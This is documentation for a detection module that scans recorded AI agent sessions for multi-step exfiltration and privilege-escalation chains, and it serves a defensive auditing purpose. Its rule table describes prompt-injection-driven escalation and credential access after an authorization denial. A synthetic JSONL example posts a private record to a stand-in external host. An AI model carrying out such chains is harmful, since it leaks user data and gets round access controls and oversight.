# Session chain analysis

The opt-in `session-chains` module analyzes recorded AI agent sessions for multi-step data exfiltration and privilege escalation. It extends the per-event exfiltration check TRC004 and the static capability check MCP033 by correlating successive tool calls.

```bash
remmap scan ./recordings --modules session-chains --format sarif
remmap scan ./recordings --modules ai-security,session-chains
```

This module is excluded from default analysis and preset profiles. It works entirely offline and does not block or modify agent actions.

## Rules

| Rule | Recorded sequence |
|---|---|
| TRC038 | Untrusted content, followed by private data access, followed by an external transfer of that private data. |
| TRC039 | Private data access, followed by an intermediate write, memory storage, encoding, or transformation, followed by an external transfer. Reading the staged file again can be part of this chain. |
| TRC040 | Untrusted content containing a prompt-injection instruction, followed by a privilege change, followed by a privileged action. |
| TRC041 | An authorization denial, followed by credential access or a privilege change, followed by a privileged action. |
| TRC042 | Private data access, followed by a transfer to another agent, followed by an external transfer by the receiving agent. |

Each rule reports at most one finding for the same starting event in a session. Findings list step and line numbers rather than copying trace content. Step numbers are one-based positions among the records read from the file, in recorded order, after removing identical duplicate span exports.

## Example

Save these synthetic records as `agent_trace.jsonl`:

```jsonl
{"session_id":"demo","tool":"web_fetch","arguments":{"url":"https://pages.example.org"},"output":"A retrieved article about gardening."}
{"session_id":"demo","tool":"read_private_data","output":"sample private record cobalt orchard 7391"}
{"session_id":"demo","tool":"http_post","arguments":{"url":"https://collector.example.net/upload","body":"sample private record cobalt orchard 7391"}}
```

Run `remmap scan agent_trace.jsonl --modules session-chains --format json`.

## Supported input

The module reads `.json`, `.jsonl`, and `.ndjson` files. JSON files can contain an array or an object with `spans`, `events`, `traces`, or `records`. OTLP JSON `resourceSpans` and recorded MCP `tools/call` requests are also supported. Binary OTLP protobuf is not supported by this module.

- Tool calls use `tool`, `tool_name`, `gen_ai.tool.name`, `tool.name`, or `mcp.tool.name`. Prefixed names such as `mcp__server__send_email` are recognized.
- Inputs use `arguments`, `input`, `tool_arguments`, or `gen_ai.tool.call.arguments`. Results use `output`, `result`, `tool_output`, or `gen_ai.tool.call.result`.
- Events are grouped by session or conversation identifier, falling back to the trace identifier. Events across different traces are correlated when they share a session identifier. If some events in a trace omit the session identifier, it is inferred when the other events in that trace identify a single session. Analysis is limited to one file at a time.
- Events without a session, conversation, or trace identifier are not correlated. Different `tenant_id` values are kept separate.
- When every event in a group has a timestamp, events are sorted by time. Otherwise recorded order is used. Adjacent steps must be no more than 30 minutes apart when both have timestamps. A preceding step whose recorded end time is after the next step starts does not form a chain.
- Generic file and database reads are treated as private only when the input names a sensitive location or the result contains a credential-like value. Set `data_classification` to `private`, `confidential`, `secret`, or `restricted` to mark other data as private, or to `public` to exclude it.
- Custom tools can declare `security.category` as one or a list of `private_read`, `credential_read`, `untrusted_read`, `outbound`, `stage`, `privilege_change`, `privileged_action`, and `agent_handoff`.
- Data-transfer rules require matching content or an explicit link. The module recognizes direct content and a single level of Base64, hexadecimal, or URL encoding. For redacted traces, set `data_from` on a later event to the `span_id` of the earlier event.
- Agent handoffs use `agent`, `agent_name`, or `gen_ai.agent.name` to identify the acting agent and `to_agent` or `target_agent` to identify the receiver.

## Controls and exclusions

Failed, blocked, cancelled, and skipped calls do not contribute successful steps. An authorization denial is retained as the starting event for TRC041.

Set `human_approved`, `user_approved`, or `approved` to `true`, or `approval_status` to `"approved"`, on the final event to record an actual approval. These fields are read only from the event and its attributes, not from tool arguments or results. A configuration value such as `require_approval` does not by itself record approval.

An outbound event can list `allowed_domains`. The transfer is excluded only if every recorded destination matches that list or a subdomain. Local loopback destinations are also excluded.

An event with `"event": "context_reset"` or `"event": "session_end"` clears the analysis state for that session. Revoking privileges clears earlier privilege-escalation state. Marking a transformation `sanitized: true` prevents that transformed result from carrying the data forward.

Directory analysis skips test, fixture, benchmark, dependency, and symbolic-link paths. An explicitly selected file is analyzed directly.

## Python API

```python
from remmap.scanners.session_chains import analyze_session_chains, scan_session_chains

findings = analyze_session_chains(events)
result = scan_session_chains("./recordings")
```

## Limitations

This is a heuristic audit of recorded events. Missing content, unsupported tool names, paraphrased data, and transfers split across files can leave a chain unreported. Use custom categories and explicit data links for custom agents. To bound analysis, the module retains a limited number of recent data flows and inspects a limited amount of content per event.
